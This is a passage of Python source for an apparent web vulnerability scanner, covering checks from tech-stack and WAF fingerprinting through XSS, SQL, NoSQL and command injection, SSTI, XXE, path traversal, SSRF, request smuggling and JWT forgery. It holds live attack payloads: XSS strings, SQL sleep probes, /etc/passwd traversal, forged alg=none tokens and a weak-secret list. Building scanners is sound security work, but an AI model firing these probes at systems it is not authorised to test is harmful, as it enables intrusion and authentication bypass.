                     "server_disclosure", "A05")

    # =====================================================  4. tech stack
    def m_tech_stack(self):
        r = self.get_home()
        if r is None:
            return
        gen = re.search(r'<meta[^>]+name=["\']generator["\'][^>]+content=["\']([^"\']+)', r.text, re.I)
        if gen:
            self.add("info", "Generator meta tag disclosed", gen.group(1),
                     gen.group(0)[:120], "tech_stack", "A05")
        for pattern, name, _ in CMS_MARKERS:
            if re.search(pattern, r.text, re.I):
                self.add("info", f"CMS/framework detected: {name}",
                         "Use version-specific exploit knowledge carefully",
                         pattern, "tech_stack", "A06")

    # =====================================================  5. WAF fingerprint
    def m_waf_fingerprint(self):
        r = self.get_home()
        if r is None:
            return
        blob = (json.dumps(dict(r.headers)) + r.text[:2000]).lower()
        for pattern, name in WAF_SIGNATURES:
            if re.search(pattern, blob):
                self.add("info", f"WAF/proxy detected: {name}",
                         "Payload tuning or IP rotation may be required",
                         pattern, "waf_fingerprint", "A05")

    # =====================================================  6. reflected XSS
    def m_reflected_xss(self):
        xss_payloads = [
            '<script>alert(1)</script>', '<img src=x onerror=alert(1)>',
            '"><script>alert(1)</script>', "'><script>alert(1)</script>",
            '<svg onload=alert(1)>', '<body onload=alert(1)>',
            '<iframe src=javascript:alert(1)>', '<svg><animate onbegin=alert(1)>',
        ]
        xss_file = os.path.join(os.path.dirname(os.path.abspath(__file__)), "xss-inject.txt")
        if os.path.exists(xss_file):
            try:
                xss_marker_re = re.compile(
                    r"[<>\"']|javascript:|data:|%3c|&#|\\x3c|\\u003c|&lt;", re.I)
                with open(xss_file, "r", errors="ignore") as fh:
                    file_payloads = [ln.strip() for ln in fh
                                     if ln.strip() and not ln.startswith("#")
                                     and ln.strip("=").strip("-").strip() != ""
                                     and "evil.com" not in ln and len(ln.strip()) > 8
                                     and xss_marker_re.search(ln)]
                if file_payloads:
                    xss_payloads = file_payloads[:MAX_PAYLOADS_PER_PARAM]
            except OSError:
                pass
        targets = self.param_targets(["q", "search", "msg", "comment", "name",
                                      "text", "body"])[:10]
        tested = set()
        for probe_url, param in targets[:10]:
            if (probe_url, param) in tested:
                continue
            tested.add((probe_url, param))
            for payload in xss_payloads[:MAX_PAYLOADS_PER_PARAM]:
                resp = self.probe(probe_url, param, payload)
                if resp is None:
                    continue
                if payload in resp.text:
                    self.add("high", f"Reflected XSS in param '{param}'",
                             f"Raw payload reflected without encoding at {self.short(probe_url)}",
                             f"payload={payload[:80]}", "reflected_xss", "A03")
                    break

    # =====================================================  7. DOM XSS
    def m_dom_xss(self):
        r = self.get_home()
        if r is None:
            return
        pages = [(self.base_url, r.text)]
        for path in ("/dom", "/search", "/greet", "/greeting", "/profile"):
            r2 = self.safe_get(self.base_url + path)
            if r2 is not None:
                pages.append((self.base_url + path, r2.text))
        for script_src in re.findall(r'<script[^>]+src=["\']([^"\']+)', r.text, re.I)[:5]:
            url = urllib.parse.urljoin(self.base_url + "/", script_src)
            resp = self.safe_get(url)
            if resp is not None:
                pages.append((url, resp.text))
        sink_re = re.compile(
            r"(innerHTML|outerHTML|document\.write(?:ln)?|insertAdjacentHTML|eval\(|"
            r"setTimeout|Function\(|jQuery\.globalEval)"
            r"[^;\n]{0,80}(location\.(hash|search|href)|document\.URL|document\.referrer|"
            r"window\.name|postMessage)", re.I)
        seen_titles = set()
        for url, text in pages:
            for m in sink_re.finditer(text):
                title = f"DOM XSS sink: {m.group(1).strip('( ')}"
                if title in seen_titles:
                    continue
                seen_titles.add(title)
                self.add("medium", f"Dangerous DOM sink with source data ({self.short(url)})",
                         f"{m.group(1)} receives data from a browser-controlled source",
                         m.group(0)[:160], "dom_xss", "A03")
        # heuristic: sink and browser-controlled source in the same script
        src_re = re.compile(r"location\.(hash|search|href)|document\.URL|"
                            r"document\.referrer|window\.name|"
                            r"new URLSearchParams\(location", re.I)
        sink_only = re.compile(r"\.(innerHTML|outerHTML)\s*=|"
                               r"document\.write(?:ln)?\(|eval\(", re.I)
        for url, text in pages:
            sm, km = src_re.search(text), sink_only.search(text)
            if sm and km:
                self.add("medium",
                         f"DOM sink + browser-controlled source ({self.short(url)})",
                         "innerHTML/document.write style sink and a location-based "
                         "source share the same script - manual DOM XSS review "
                         "recommended",
                         f"sink={km.group(0)[:60]} source={sm.group(0)[:60]}",
                         "dom_xss", "A03")
                break

    # =====================================================  8. HTML injection
    def m_html_injection(self):
        targets = self.param_targets(["title", "body", "q", "msg", "comment",
                                      "text", "content"], ("/card", "/comment"))
        probes = ["<websentry-tag>", "<b>WEBS-HTML-CANARY</b>", "\"><h1>WEBS-HTML-CANARY</h1>"]
        tested = set()
        for probe_url, param in targets[:6]:
            if (probe_url, param) in tested:
                continue
            tested.add((probe_url, param))
            for probe in probes:
                resp = self.probe(probe_url, param, probe)
                if resp is None:
                    continue
                if probe in resp.text or "WEBS-HTML-CANARY" in resp.text:
                    self.add("medium", f"HTML injection in param '{param}'",
                             f"Attacker-controlled markup injected at {self.short(probe_url)}",
                             f"probe={probe}", "html_injection", "A03")
                    break

    # =====================================================  9. SQLi error-based
    def m_sqli_error(self):
        probes = ["'", "\"", "1'", "1\"", "1 OR 1=1-- -", "' OR '1'='1"]
        targets = self.param_targets(["q", "id", "search", "user"])[:8]
        targets += [(self.base_url + ep, "id") for ep in SQLI_PROBE_ENDPOINTS]
        targets += self.discover_form_targets()[:8]
        tested = set()
        for probe_url, param in targets[:18]:
            if (probe_url, param) in tested:
                continue
            tested.add((probe_url, param))
            for probe in probes:
                resp = self.probe(probe_url, param, probe)
                if resp is None:
                    continue
                body = resp.text.lower()
                for db, pattern in SQLI_ERROR_SIGNATURES:
                    m = re.search(pattern, body, re.I)
                    if m:
                        self.add("high", f"SQLi error leak ({db}) via '{param}'",
                                 f"Database error at {self.short(probe_url)}: {m.group(0)[:60]}",
                                 f"probe={probe} matched={m.group(0)}", "sqli_error", "A03")
                        break
                else:
                    continue
                break

    # ===================================================== 10. SQLi boolean-based
    def m_sqli_boolean(self):
        candidates = self.param_targets(["q", "id", "user", "name", "item"])[:12]
        candidates += [(self.base_url + ep, "id") for ep in SQLI_PROBE_ENDPOINTS]
        pairs = [("1' AND '1'='1", "1' AND '1'='2"),
                 ("x' OR 1=1-- -", "x' OR 1=2-- -"),
                 ("x') OR ('1'='1", "x') OR ('1'='2")]
        for probe_url, param in candidates:
            r_base = self.probe(probe_url, param, "1")
            if r_base is None or r_base.status_code >= 400:
                continue
            for true_p, false_p in pairs:
                r_true = self.probe(probe_url, param, true_p)
                r_false = self.probe(probe_url, param, false_p)
                if r_true is None or r_false is None:
                    continue
                lb, lt, lf = len(r_base.content), len(r_true.content), len(r_false.content)
                if lb > 0 and abs(lt - lb) <= lb * 0.2 and abs(lf - lb) > lb * 0.35 \
                   and r_true.status_code == r_base.status_code:
                    self.add("medium", f"Boolean-based SQLi possible via '{param}'",
                             f"{true_p} matches baseline but {false_p} differs at "
                             f"{self.short(probe_url)}",
                             f"len_base={lb} len_true={lt} len_false={lf}",
                             "sqli_boolean", "A03")
                    return

    # ===================================================== 11. SQLi time-based
    def m_sqli_time(self):
        if self.fast:
            return
        candidates = self.param_targets(["q", "id", "user", "name", "item"])[:8]
        candidates += [(self.base_url + ep, "id") for ep in SQLI_PROBE_ENDPOINTS]
        for probe_url, param in candidates:
            r0, t0 = self.probe_timed(probe_url, param, "1")
            if r0 is None or r0.status_code >= 400:
                continue
            for tp in ("1' AND SLEEP(4)-- -", "x' AND SLEEP(4)-- -",
                       "1; WAITFOR DELAY '0:0:4'--"):
                r1, t1 = self.probe_timed(probe_url, param, tp)
                if r1 is None:
                    continue
                elapsed = t1 - t0
                if elapsed >= 3.5:
                    self.add("high", f"Time-based SQLi possible via '{param}'",
                             f"Response delayed ~{elapsed:.1f}s with SLEEP/WAITFOR payload at "
                             f"{self.short(probe_url)}",
                             f"baseline={t0:.1f}s delayed={elapsed:.1f}s", "sqli_time", "A03")
                    return

    # ===================================================== 12. NoSQL injection
    def m_nosql_injection(self):
        targets = [(self.base_url + p, "") for p in
                   ("/login", "/api/login", "/api/auth", "/auth", "/signin",
                    "/nosql-login", "/user", "/api/user", "/")]
        for url, _ in targets:
            resp = self.safe_post(url, data=NOSQL_PAYLOADS)
            if resp is None:
                continue
            if re.search(NOSQL_SUCCESS_SIG, resp.text, re.I):
                self.add("high", f"NoSQL injection auth bypass at {self.short(url)}",
                         "Response suggests $ne/$gt/$regex operator bypass accepted",
                         f"payload={NOSQL_PAYLOADS}", "nosql_injection", "A03")
                return
            if re.search(NOSQL_ERROR_SIG, resp.text, re.I):
                self.add("medium", f"NoSQL operator error leaked at {self.short(url)}",
                         "Backend parsed Mongo operators - injection surface",
                         resp.text[:120], "nosql_injection", "A03")
                return

    # ===================================================== 13. LDAP injection
    def m_ldap_injection(self):
        targets = self.param_targets(["uid", "user", "cn", "mail", "username"],
                                     ("/ldap", "/ldapsearch", "/search", "/directory"))
        for probe_url, param in targets[:8]:
            for probe in LDAP_PROBES:
                resp = self.probe(probe_url, param, probe)
                if resp is None:
                    continue
                m = re.search(LDAP_ERROR_SIG, resp.text, re.I)
                if m and m.group(0).lower() not in probe_url.lower():
                    self.add("high", f"LDAP injection possible via '{param}'",
                             f"LDAP error surfaced at {self.short(probe_url)}",
                             f"probe={probe} matched={m.group(0)}", "ldap_injection", "A03")
                    return

    # ===================================================== 14. XPath injection
    def m_xpath_injection(self):
        targets = self.param_targets(["user", "username", "login", "id", "q"],
                                     ("/xpath", "/xml", "/search"))
        for probe_url, param in targets[:8]:
            for probe in XPATH_PROBES:
                resp = self.probe(probe_url, param, probe)
                if resp is None:
                    continue
                m = re.search(XPATH_ERROR_SIG, resp.text, re.I)
                if m and m.group(0).lower() not in probe_url.lower():
                    self.add("high", f"XPath injection possible via '{param}'",
                             f"XPath error surfaced at {self.short(probe_url)}",
                             f"probe={probe}", "xpath_injection", "A03")
                    return

    # ===================================================== 15. Command injection
    def m_command_injection(self):
        targets = self.param_targets(CMDI_PARAM_NAMES,
                                     ("/ping", "/cmd", "/exec", "/tools/ping",
                                      "/network", "/diagnostics"))
        for probe_url, param in targets[:6]:
            # error-based first (cheap)
            resp = self.probe(probe_url, param, CMDI_ERR_PAYLOAD)
            if resp is not None:
                for sig, why in CMDI_ERROR_SIGS:
                    m = re.search(sig, resp.text, re.I)
                    if m:
                        self.add("high", f"Command injection via '{param}' (output echoed)",
                                 why + f" at {self.short(probe_url)}",
                                 f"payload={CMDI_ERR_PAYLOAD}", "command_injection", "A03")
                        break
                else:
                    if not self.fast:
                        # time-based fallback
                        r0, t0 = self.probe_timed(probe_url, param, "127.0.0.1")
                        r1, t1 = self.probe_timed(probe_url, param, CMDI_TIME_PAYLOAD)
                        if r0 is not None and r1 is not None and (t1 - t0) >= 3.5:
                            self.add("high", f"Command injection via '{param}' (time-based)",
                                     f"Response delayed {t1 - t0:.1f}s by sleep payload at "
                                     f"{self.short(probe_url)}",
                                     f"payload={CMDI_TIME_PAYLOAD}", "command_injection", "A03")
                    continue
                break

    # ===================================================== 16. SSTI
    def m_ssti(self):
        targets = self.param_targets(SSTI_PARAM_NAMES,
                                     ("/ssti", "/render", "/template", "/preview",
                                      "/mail", "/page"))
        for probe_url, param in targets[:10]:
            for payload, marker, engine in SSTI_PAYLOADS:
                resp = self.probe(probe_url, param, payload)
                if resp is None:
                    continue
                if marker in resp.text and payload not in resp.text:
                    sev = "high" if engine.startswith("Jinja") else "medium"
                    self.add(sev, f"SSTI ({engine}) via param '{param}'",
                             f"Template math evaluated server-side at {self.short(probe_url)}",
                             f"payload={payload} -> {marker}", "ssti", "A03")
                    return
        # Python str.format SSTI: field access renders config objects - probe
        # "{CONFIG}" and look for newly leaked config/secret artifacts
        for probe_url, param in targets[:6]:
            r_base = self.probe(probe_url, param, "websentry")
            base_low = r_base.text.lower() if r_base is not None else ""
            r_cfg = self.probe(probe_url, param, "{CONFIG}")
            if r_cfg is None:
                continue
            low_cfg = r_cfg.text.lower()
            if "template render error" in low_cfg or "traceback" in low_cfg:
                continue
            if any(tok in low_cfg and tok not in base_low
                   for tok in ("secret", "password", "{'")):
                self.add("high", f"str.format SSTI via param '{param}'",
                         "Python .format() evaluates user-controlled template "
                         "input - config/attribute access leaks secrets at "
                         + self.short(probe_url),
                         "{CONFIG} rendered config/secret data",
                         "ssti", "A03")
                return

    # ===================================================== 17. XXE
    def m_xxe(self):
        endpoints = [self.base_url + p for p in
                     ("/xml", "/api/xml", "/xmlrpc.php", "/upload", "/import",
                      "/api", "/soap", "/saml")]
        for url in endpoints:
            for payload, label in ((XXE_PAYLOAD_OOB, "entity resolved in-band"),
                                   (XXE_PAYLOAD_BLIND, "entity processing error")):
                resp = self.safe_post(url, data=payload,
                                      headers={"Content-Type": "application/xml"})
                if resp is None:
                    continue
                if "WEBS-XXE-CANARY" in resp.text:
                    self.add("high", f"XXE at {self.short(url)} ({label})",
                             "Custom XML entity resolved by server - file read/SSRF possible",
                             payload[:100], "xxe", "A03")
                    return
                m = re.search(XXE_ERROR_SIG, resp.text, re.I)
                if m and "<!DOCTYPE" in payload:
                    self.add("high", f"XXE surface at {self.short(url)} (entity error leak)",
                             "XML parser processes DOCTYPE/entities", m.group(0)[:80],
                             "xxe", "A03")
                    return

    # ===================================================== 18. Path traversal / LFI
    def m_path_traversal(self):
        targets = self.param_targets(TRAVERSAL_PARAM_NAMES,
                                     ("/file", "/download", "/page", "/static", "/doc"))
        for probe_url, param in targets[:8]:
            for payload in TRAVERSAL_PAYLOADS[:5]:
                resp = self.probe(probe_url, param, payload)
                if resp is None:
                    continue
                if re.search(LINUX_PASSWD_SIG, resp.text):
                    self.add("high", f"Path traversal / LFI via '{param}' (/etc/passwd read)",
                             f"Linux passwd contents returned at {self.short(probe_url)}",
                             f"payload={payload}", "path_traversal", "A01")
                    return
                if re.search(WIN_INI_SIG, resp.text):
                    self.add("high", f"Path traversal / LFI via '{param}' (win.ini read)",
                             f"Windows win.ini contents returned at {self.short(probe_url)}",
                             f"payload={payload}", "path_traversal", "A01")
                    return

    # ===================================================== 19. PHP wrappers
    def m_lfi_wrappers(self):
        targets = self.param_targets(TRAVERSAL_PARAM_NAMES[:8],
                                     ("/file", "/download", "/page", "/include"))
        wrapper = "php://filter/convert.base64-encode/resource=index"
        for probe_url, param in targets[:6]:
            resp = self.probe(probe_url, param, wrapper)
            if resp is None:
                continue
            if re.search(LFI_WRAPPER_SIG, resp.text):
                self.add("high", f"PHP wrapper LFI via '{param}'",
                         f"php://filter base64 output returned at {self.short(probe_url)}",
                         wrapper, "lfi_wrappers", "A03")
                return

    # ===================================================== 20. RFI
    def m_rfi(self):
        targets = self.param_targets(RFI_PARAM_NAMES[:8], ("/include", "/page", "/view"))
        for probe_url, param in targets[:6]:
            resp = self.probe(probe_url, param, RFI_CANARY_URL)
            if resp is None:
                continue
            if "WEBSENTRY-RFI-MARKER-CANARY" in resp.text and \
               "websentry-canary.test" in resp.text:
                self.add("high", f"Remote File Inclusion via '{param}'",
                         f"Remote canary content included at {self.short(probe_url)} "
                         f"(leads to RCE)",
                         RFI_CANARY_URL, "rfi", "A03")
                return

    # ===================================================== 21. SSRF
    def m_ssrf(self):
        targets = self.param_targets(SSRF_PARAM_NAMES,
                                     ("/fetch", "/proxy", "/webhook", "/report",
                                      "/import", "/url", "/link"))
        for probe_url, param in targets[:8]:
            r_base = self.probe(probe_url, param, "websentry-baseline",
                                allow_redirects=False)
            base_text = r_base.text if r_base is not None else ""
            for payload_tmpl, sig, sev, why in SSRF_PAYLOADS:
                payload = payload_tmpl.replace("{port}", str(self.port))
                resp = self.probe(probe_url, param, payload,
                                  allow_redirects=False)
                if resp is None:
                    continue
                if re.search(sig, resp.text, re.I) and \
                   not re.search(sig, base_text, re.I):
                    self.add(sev, f"SSRF via '{param}' - {why}",
                             f"Server fetched internal/metadata URL at "
                             f"{self.short(probe_url)}",
                             f"payload={payload}", "ssrf", "A10")
                    return

    # ===================================================== 22. Open redirect
    def m_open_redirect(self):
        targets = self.param_targets(OPEN_REDIRECT_PARAM_NAMES[:12],
                                     ("/redirect", "/go", "/out", "/link", "/r", "/login"))
        tested = set()
        for probe_url, param in targets[:8]:
            if (probe_url, param) in tested:
                continue
            tested.add((probe_url, param))
            for evil in OPEN_REDIRECT_EVASIONS[:3]:
                resp = self.probe(probe_url, param, evil,
                                  allow_redirects=False)
                if resp is None:
                    continue
                sub_resps = getattr(resp, "responses", [resp])
                for sub in sub_resps:
                    loc = sub.headers.get("Location", "")
                    if 300 <= sub.status_code < 400 and "websentry-evil.test" in loc:
                        self.add("high", f"Open redirect via '{param}'",
                                 f"302 Location to attacker domain at {self.short(probe_url)}",
                                 f"Location: {loc}", "open_redirect", "A01")
                        return
                body_head = resp.text[:3000].lower()
                if "websentry-evil.test" in body_head and \
                   ("http-equiv=refresh" in body_head or "window.location" in body_head):
                    self.add("medium", f"Open redirect (client-side) via '{param}'",
                             f"JS/meta redirect to attacker domain at {self.short(probe_url)}",
                             evil, "open_redirect", "A01")
                    return

    # ===================================================== 23. CRLF injection
    def m_crlf_injection(self):
        for payload in CRLF_PAYLOADS:
            resp = self.safe_get(f"{self.base_url}/{payload}", allow_redirects=False)
            if resp is None:
                continue
            hdr_blob = "\n".join(f"{k}: {v}" for k, v in resp.headers.items()).lower()
            if "x-injected: websentry" in hdr_blob or \
               ("set-cookie: websentry=crlf-injected" in hdr_blob) or \
               resp.text.startswith("<html>websentry"):
                self.add("high", "CRLF / HTTP response splitting",
                         "Injected headers/body reflected in response",
                         f"path=/{payload}", "crlf_injection", "A05")
                return
        # parameter-based response splitting (e.g. /jump?next=)
        crlf_targets = self.param_targets(["next", "to", "url", "redirect", "goto"],
                                          ("/jump", "/redirect", "/go", "/out"))
        tested = set()
        for probe_url, param in crlf_targets[:6]:
            if (probe_url, param) in tested:
                continue
            tested.add((probe_url, param))
            for suffix in ("\r\nX-Injected: websentry",
                           "\r\nSet-Cookie: websentry=crlf-injected"):
                value = "https://websentry-evil.test" + suffix
                resp = self.safe_get(self.with_param(probe_url, param, value),
                                     allow_redirects=False)
                if resp is None:
                    continue
                hdr_blob = "\n".join(f"{k}: {v}"
                                     for k, v in resp.headers.items()).lower()
                if "x-injected: websentry" in hdr_blob or \
                   "websentry=crlf-injected" in hdr_blob:
                    self.add("high", "CRLF / header injection via parameter",
                             "Injected CRLF produced a new response header at "
                             + self.short(probe_url),
                             self.with_param(probe_url, param, value)[:140],
                             "crlf_injection", "A05")
                    return

    # ===================================================== 24. Host header injection
    def m_host_header_injection(self):
        evil = "websentry-evil.test"
        paths = ["/", "/password-reset", "/reset", "/login", "/forgot-password",
                 "/password-reset/confirm"]
        for path in paths:
            url = self.base_url + path
            for headers in ({"Host": evil}, {"X-Forwarded-Host": evil}):
                resp = self.safe_get(url, allow_redirects=False, headers=headers)
                if resp is None:
                    continue
                loc = resp.headers.get("Location", "")
                blob = loc + resp.text[:2000]
                if evil in blob and path != "/":
                    sev = "high" if 300 <= resp.status_code < 400 else "medium"
                    self.add(sev, f"Host header injection at {path}",
                             f"Application trusts attacker-controlled Host header",
                             f"Location: {loc[:120]}", "host_header_injection", "A05")
                    return
        # form-POST variant: reset-password style flows build links from Host
        for path in paths:
            url = self.base_url + path
            meta = self.form_meta().get(url)
            if not (meta and meta.get("fields") and meta.get("method") == "POST"):
                continue
            data = {f: "websentry-victim@example.com" for f in meta["fields"]}
            for headers in ({"Host": evil}, {"X-Forwarded-Host": evil}):
                resp = self.safe_post(url, data=data, headers=headers)
                if resp is None:
                    continue
                blob = resp.text[:4000]
                if evil in blob:
                    self.add("high", f"Host header injection at {path} (form POST)",
                             "Reset/confirmation link built from attacker-controlled "
                             "Host header - password-reset poisoning",
                             f"POST {path} with Host: {evil}",
                             "host_header_injection", "A05")
                    return

    # ===================================================== 25. Cache poisoning
    def m_cache_poisoning(self):
        poison = f"websentry-poison-{CANARY}.test"
        candidates = ["/cache", "/", "/index", "/home", "/page"]
        for path in candidates:
            url = self.base_url + path
            r1 = self.safe_get(url, allow_redirects=False,
                               headers={"X-Forwarded-Host": poison})
            if r1 is None:
                continue
            if poison not in r1.text[:4000]:
                continue
            r2 = self.safe_get(url, allow_redirects=False)
            if r2 is not None and poison in r2.text[:4000]:
                self.add("high", f"Web cache poisoning at {path}",
                         "Poisoned header value persisted for subsequent users",
                         f"X-Forwarded-Host: {poison}", "cache_poisoning", "A05")
                return
            self.add("medium", f"Header reflection at {path} (cache poisoning candidate)",
                     "X-Forwarded-Host reflected in response body",
                     poison, "cache_poisoning", "A05")
            return

    # ===================================================== 26. Request smuggling
    def m_request_smuggling(self):
        if self.fast:
            return
        probe = SMUGGLING_CLTE.replace(b"{host}", self.host.encode())
        buf1, buf2 = b"", b""
        try:
            with self._open_raw_socket(self.host, self.port, timeout=5) as s:
                s.settimeout(4)
                s.sendall(probe)
                try:
                    while len(buf1) < 8192:
                        chunk = s.recv(4096)
                        if not chunk:
                            break
                        buf1 += chunk
                except (socket.timeout, ssl.SSLWantReadError):
                    pass
                try:
                    s.sendall(f"GET / HTTP/1.1\r\nHost: {self.host}\r\n\r\n".encode())
                    while len(buf2) < 8192:
                        chunk = s.recv(4096)
                        if not chunk:
                            break
                        buf2 += chunk
                except (socket.timeout, ssl.SSLWantReadError, OSError):
                    pass
        except OSError:
            if not buf1:
                return
        combined = buf1 + buf2
        if b"websentry-smug" in combined or b"SMUGGLED" in combined:
            self.add("high", "HTTP request smuggling (CL.TE)",
                     "Smuggled request reached backend - desync detected",
                     probe.decode(errors="replace")[:200], "request_smuggling", "A05")
        elif buf1.startswith(b"HTTP/1.") and re.search(
                rb"HTTP/1.1 (400|500|501) |Unsupported method|Bad Request", buf2):
            self.add("medium", "Possible HTTP request smuggling (desync anomaly)",
                     "Second request on the same connection failed unexpectedly "
                     "- backend/frontend desync",
                     buf2[:120].decode(errors="replace"), "request_smuggling", "A05")

    # ===================================================== 27. CORS
    def m_cors(self):
        origins = ["https://websentry-evil.test", "null"]
        candidates = ["/", "/api", "/cors", "/api/users/1", "/account", "/me"]
        for path in candidates:
            url = self.base_url + path
            for origin in origins:
                resp = self.safe_get(url, allow_redirects=False,
                                     headers={"Origin": origin})
                if resp is None:
                    continue
                acao = resp.headers.get("Access-Control-Allow-Origin", "")
                acac = resp.headers.get("Access-Control-Allow-Credentials", "").lower()
                if not acao:
                    continue
                if acao == origin and origin != "null":
                    sev = "high" if acac == "true" else "medium"
                    self.add(sev, f"CORS reflects arbitrary Origin at {path}",
                             f"ACAO echoes attacker origin "
                             f"{'with credentials' if acac == 'true' else ''}",
                             f"Origin: {origin} -> ACAO: {acao}", "cors", "A05")
                    return
                if acao == "*" and acac == "true":
                    self.add("high", f"CORS wildcard with credentials at {path}",
                             "Browsers reject this combo but proxies may not",
                             acao, "cors", "A05")
                    return

    # ===================================================== 28. Clickjacking
    def m_clickjacking(self):
        r = self.get_home()
        if r is None:
            return
        h = {k.lower() for k in r.headers}
        csp = r.headers.get("Content-Security-Policy", "")
        if "x-frame-options" not in h and "frame-ancestors" not in csp.lower():
            self.add("medium", "Page can be framed (clickjacking)",
                     "No X-Frame-Options / CSP frame-ancestors",
                     "GET /", "clickjacking", "A05")

    # ===================================================== 29. CSP weakness
    def m_csp_weakness(self):
        r = self.get_home()
        if r is None:
            return
        csp = r.headers.get("Content-Security-Policy", "")
        if not csp:
            return
        low = csp.lower()
        if "script-src" in low and ("unsafe-inline" in low or "unsafe-eval" in low):
            self.add("medium", "Weak CSP: unsafe-inline/unsafe-eval",
                     "CSP can be bypassed easily with inline scripts",
                     csp[:200], "csp_weakness", "A05")
        if re.search(r"script-src[^;]*\*", low):
            self.add("medium", "Weak CSP: wildcard source",
                     "script-src * allows any host to load scripts",
                     csp[:200], "csp_weakness", "A05")
        if "default-src * data:" in low:
            self.add("low", "Permissive CSP default-src",
                     "Wildcard default-src reduces CSP value",
                     csp[:200], "csp_weakness", "A05")

    # ===================================================== 30. CSRF
    def m_csrf(self):
        pages = ["/", "/login", "/signup", "/register", "/transfer", "/settings"]
        for path in pages:
            r = self.safe_get(self.base_url + path)
            if r is None:
                continue
            forms = re.findall(r"<form[^>]*>", r.text, re.I)
            for form in forms:
                low = form.lower()
                if "method=\"post\"" not in low and "method='post'" not in low \
                   and "method=post" not in low:
                    continue
                inputs = re.findall(r"<input[^>]*name=['\"]?([^'\" >]+)", r.text, re.I)
                token_names = ("csrf", "token", "nonce", "_csrf", "authenticity")
                has_token = any(any(t in name.lower() for t in token_names)
                                for name in inputs)
                if not has_token:
                    action = re.search(r"action=['\"]?([^'\" >]+)", form)
                    self.add("medium", f"CSRF: POST form without token at {path}",
                             "No anti-CSRF token field in form",
                             form[:150], "csrf", "A01")
                    break

    # ===================================================== 31. JWT flaws
    def _find_jwt_token(self):
        """Return (cookie_name, jwt_string) or (None, jwt_string) from anywhere."""
        jwt_re = re.compile(r"eyJ[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{0,}")
        token = None
        name = None
        resp = self.safe_post(self.base_url + "/login",
                              data={"user": "websentry", "pass": "websentry"})
        if resp is not None:
            # use the cookie jar: requests combines duplicate Set-Cookie headers,
            # so parsing the raw header picks the wrong cookie name
            for ck in self.session.cookies:
                m = jwt_re.search(ck.value or "")
                if m:
                    name = ck.name
                    token = m.group(0)
                    break
        if token is None:
            resp = self.get_home()
            if resp is not None:
                m = jwt_re.search(resp.text)
                if m:
                    token = m.group(0)
        if token is None:
            for cookie in self.session.cookies:
                m = jwt_re.search(cookie.value or "")
                if m:
                    name = cookie.name
                    token = m.group(0)
        return name, token

    @staticmethod
    def _b64url_encode(raw):
        return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

    @staticmethod
    def _b64url_decode(seg):
        seg = seg + "=" * (-len(seg) % 4)
        try:
            return base64.urlsafe_b64decode(seg)
        except Exception:
            return b""

    def _fetch_jwt_token(self):
        """Best-effort: obtain a token from common JWT issuance endpoints."""
        for path in ("/jwt/login", "/jwt", "/api/token", "/auth/token", "/token"):
            resp = self.safe_get(self.base_url + path)
            if resp is None:
                continue
            m = re.search(r'"token"\s*:\s*"([^"]+\.[^"]+\.[^"]*)"', resp.text)
            if m:
                return m.group(1)
        return None

    def m_jwt_flaws(self):
        cookie_name, token = self._find_jwt_token()
        if not token:
            token = self._fetch_jwt_token()
            cookie_name = ""
        if not token or token.count(".") != 2:
            return
        head_b64, payload_b64, sig_b64 = token.split(".")
        try:
            header = json.loads(self._b64url_decode(head_b64) or b"{}")
            payload = json.loads(self._b64url_decode(payload_b64) or b"{}")
        except Exception:
            return
        if not isinstance(header, dict) or "alg" not in header:
            return
        # missing expiry
        if "exp" not in payload:
            self.add("low", "JWT has no exp (expiry) claim",
                     "Tokens may be replayable indefinitely",
                     token[:80], "jwt_flaws", "A07")
        # alg:none bypass
        none_header = self._b64url_encode(json.dumps({"alg": "none", "typ": "JWT"}).encode())
        none_token = f"{none_header}.{payload_b64}."
        profile_paths = ["/profile", "/me", "/api/me", "/user", "/api/user", "/account"]
        hit = False
        for path in profile_paths:
            # standalone request (not the session) so the original token
            # stored in the session cookie jar cannot mask the alg=none probe
            try:
                self._pace()
                with self._lock:
                    self.requests_made += 1
                if cookie_name:
                    hdrs = {"Cookie": f"{cookie_name}={none_token}"}
                else:
                    hdrs = {"Authorization": f"Bearer {none_token}"}
                resp = requests.get(self.base_url + path, headers=hdrs,
                                    timeout=self.timeout, verify=False,
                                    allow_redirects=False)
            except requests.RequestException:
                continue
            if resp is not None and resp.status_code == 200 and \
               re.search(r"profile|welcome|role|user", resp.text, re.I):
                hit = True
                self.add("critical",
                         f"JWT alg=none accepted at {path}",
                         "Server verifies tokens without signature - full auth bypass",
                         f"token={none_token[:60]}...", "jwt_flaws", "A07")
                break
        # dedicated JWT verification endpoints (e.g. POST /jwt/verify)
        if not hit:
            for vpath in ("/jwt/verify", "/api/jwt/verify", "/jwt/validate"):
                resp = self.safe_post(self.base_url + vpath, js={"token": none_token})
                if resp is not None and re.search(r'"valid"\s*:\s*true', resp.text):
                    self.add("critical",
                             f"JWT alg=none accepted at {vpath}",
                             "Server verifies tokens without signature check - "
                             "full auth bypass",
                             f"token={none_token[:60]}...", "jwt_flaws", "A07")
                    hit = True
                    break
        # weak secret - include secrets leaked by /.env, /debug, /config
        if not hit:
            extra_secrets = []
            for leak_path in ("/.env", "/debug", "/config"):
                rl = self.safe_get(self.base_url + leak_path)
                if rl is not None and rl.status_code == 200:
                    extra_secrets += re.findall(
                        r"(?:jwt[_-]?secret|secret|token)[\"'\s]*[=:]"
                        r"\s*[\"']?([\w\-\._]{6,})", rl.text, re.I)
            candidates_secrets = (list(dict.fromkeys(extra_secrets))[:5] +
                                  ["secret", "password", "websentry", "jwt_secret",
                                   "changeme", "123456", "key", "admin",
                                   "your-256-bit-secret"])
            for secret in candidates_secrets:
                sig = self._b64url_encode(
                    hmac.new(secret.encode(), f"{head_b64}.{payload_b64}".encode(),
                             hashlib.sha256).digest())
                if sig == sig_b64:
                    self.add("high", f"JWT signed with weak secret '{secret}'",
                             "Token can be forged for any user/role",
                             f"secret={secret}", "jwt_flaws", "A07")
                    break

    # ===================================================== 32. OAuth misconfig
    def m_oauth_misconfig(self):
        evil = "https://websentry-evil.test"
        paths = ["/oauth/authorize", "/authorize", "/oauth2/authorize", "/auth",
                 "/oauth/authorization", "/connect/authorize"]
        for path in paths:
            url = (self.base_url + path + f"?client_id=websentry-test"
                   f"&redirect_uri={urllib.parse.quote(evil)}&response_type=code")
            resp = self.safe_get(url, allow_redirects=False)
            if resp is None:
                continue
            loc = resp.headers.get("Location", "")
            if 300 <= resp.status_code < 400 and "websentry-evil.test" in loc:
                self.add("high", f"OAuth redirect_uri not validated at {path}",
